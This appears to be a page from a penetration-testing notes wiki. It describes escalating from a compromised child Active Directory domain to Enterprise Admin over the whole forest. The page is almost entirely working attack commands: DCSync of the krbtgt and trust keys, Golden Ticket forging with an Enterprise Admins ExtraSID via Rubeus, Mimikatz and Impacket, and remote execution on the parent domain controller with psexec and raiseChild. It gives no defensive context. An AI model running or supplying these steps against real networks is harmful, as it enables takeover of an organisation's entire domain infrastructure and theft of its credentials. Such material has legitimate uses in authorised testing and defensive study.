# Child → Parent Forest Root Escalation

Within a single Active Directory forest, **SID Filtering is not enforced by default** on child-to-parent trusts. If you compromise a child domain (`DCSync` / Domain Admin), adding the forest root's **Enterprise Admins** SID (`<ROOT_DOMAIN_SID>-519`) as an ExtraSID grants Enterprise Admin across the entire forest.

{% hint style="important" %}
**Key Distinction (Golden Ticket vs. Inter-Realm TGT):**
- **Golden Ticket + ExtraSIDs** uses the **child domain's `krbtgt` key** (forges a TGT directly).
- **Inter-Realm Referral TGT** uses the **child→parent Trust Key** (requests a referral TGS from the parent DC).
{% endhint %}

---

## 1. Enumerate SIDs

```powershell
# Child domain SID
Get-DomainSID

# Parent / Forest Root Enterprise Admins SID (-519)
(Get-DomainGroup -Domain <PARENT_DOMAIN> -Identity 'Enterprise Admins').objectsid
```

---

## 2. Extract Child `krbtgt` or Trust Key (via DCSync on Child DC)

```text
lsadump::dcsync /user:<CHILD_SHORT>\krbtgt
lsadump::dcsync /user:<PARENT_SHORT>$
```

---

## 3. Forge Ticket with `ExtraSID`

{% tabs %}
{% tab title="Windows (Rubeus / Mimikatz)" %}
```cmd
:: Golden Ticket with Enterprise Admins ExtraSID (uses child krbtgt AES256)
Rubeus.exe golden /aes256:<CHILD_KRBTGT_AES256> /sid:<CHILD_DOMAIN_SID> \
  /sids:<ENTERPRISE_ADMIN_SID> /ldap /user:Administrator /domain:<CHILD_DOMAIN> /ptt
```
```text
:: Mimikatz Golden Ticket across trust
kerberos::golden /user:Administrator /domain:<CHILD_DOMAIN> /sid:<CHILD_DOMAIN_SID> \
  /sids:<ENTERPRISE_ADMIN_SID> /aes256:<CHILD_KRBTGT_AES256> /ptt
```
{% endtab %}
{% tab title="Linux (Impacket)" %}
```bash
# Inter-Realm / ExtraSID ticket with ticketer (use child krbtgt key or trust key as appropriate)
impacket-ticketer -aesKey <CHILD_KRBTGT_AES256> -domain-sid <CHILD_DOMAIN_SID> \
  -domain <CHILD_DOMAIN> -extra-sid <ENTERPRISE_ADMIN_SID> Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec <CHILD_DOMAIN>/Administrator@<PARENT_DC> -k -no-pass

# Or automated child -> parent escalation with raiseChild
impacket-raiseChild -target-exec <PARENT_DC> <CHILD_DOMAIN>/Administrator:'<PASSWORD>'
```
{% endtab %}
{% endtabs %}

---

## 4. Verify Access on Parent DC

```powershell
ls \\<PARENT_DC>\c$
Enter-PSSession -ComputerName <PARENT_DC>
```

